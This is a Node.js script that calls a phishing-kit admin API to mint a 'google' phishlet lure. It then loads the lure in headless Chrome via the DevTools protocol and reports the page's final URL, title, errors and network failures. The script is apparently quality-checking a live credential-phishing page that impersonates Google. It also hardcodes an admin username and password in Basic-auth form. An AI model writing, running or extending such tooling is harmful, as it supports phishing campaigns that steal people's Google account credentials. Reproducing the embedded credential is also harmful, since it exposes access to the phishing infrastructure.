'use strict';
// Google lure smoke: mint, load headless, report final URL/title/errors/failures.
const fs = require('fs'); const os = require('os'); const path = require('path'); const { spawn } = require('child_process');
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const CDP = Number(process.env.CDP_PORT || 9640); const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
(async () => {
  const l = await (await fetch('https://admin.cloudcrn.live/api/lure/new', { method: 'POST', headers: { authorization: BASIC, 'content-type': 'application/json' }, body: JSON.stringify({ phishlet: 'google', label: 'gcheck' }) })).json();
  console.log('lure:', l.url);
  const profile = path.join(os.tmpdir(), 'sable-g-' + Math.random().toString(36).slice(2, 7));
  const chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${profile}`, `--remote-debugging-port=${CDP}`, 'about:blank'], { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };
  let t = null; for (let i = 0; i < 80 && !t; i++) { await sleep(250); try { const ll = await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json(); t = ll.find((x) => x.type === 'page'); } catch (e) {} }
  const ws = new WebSocket(t.webSocketDebuggerUrl); let id = 0; const errs = []; const fails = []; const reqs = [];
  await new Promise((r) => { ws.onopen = r; });
  ws.onmessage = (e) => { const m = JSON.parse(e.data); const p = m.params || {};
    if (m.method === 'Runtime.exceptionThrown') errs.push(((p.exceptionDetails.exception || {}).description || '').slice(0, 120));
    if (m.method === 'Network.loadingFailed') fails.push((p.errorText || '') + ' :: ' + ((reqs.find((r) => r.id === p.requestId) || {}).url || '').slice(0, 80));
    if (m.method === 'Network.requestWillBeSent' && p.request) { reqs.push({ id: p.requestId, url: p.request.url }); if (/cloudcrn\.live/.test(p.request.url)) reqs.keep = (reqs.keep || 0) + 1; }
  };
  const cmd = (m, p) => new Promise((res) => { const my = ++id; const h = (e) => { const x = JSON.parse(e.data); if (x.id === my) { ws.removeEventListener('message', h); res(x.result); } }; ws.addEventListener('message', h); ws.send(JSON.stringify({ id: my, method: m, params: p || {} })); });
  const ev = async (x) => { const r = await cmd('Runtime.evaluate', { expression: x, returnByValue: true, awaitPromise: true }); return r && r.result ? r.result.value : undefined; };
  await cmd('Runtime.enable'); await cmd('Network.enable'); await cmd('Page.enable');
  await cmd('Page.navigate', { url: l.url }); await sleep(30000);
  console.log('final:', await ev('location.href'));
  console.log('title:', JSON.stringify(await ev('document.title')));
  const body = await ev("document.body ? document.body.innerText : ''");
  console.log('body :', JSON.stringify(String(body).slice(0, 160)));
  console.log('errors:', errs.length); errs.slice(0, 6).forEach((e) => console.log('  ', e));
  const rf = fails.filter((f) => f && !/favicon/i.test(f));
  console.log('net failures:', rf.length); rf.slice(0, 8).forEach((f) => console.log('  ', f));
  ws.close(); cleanup(); process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
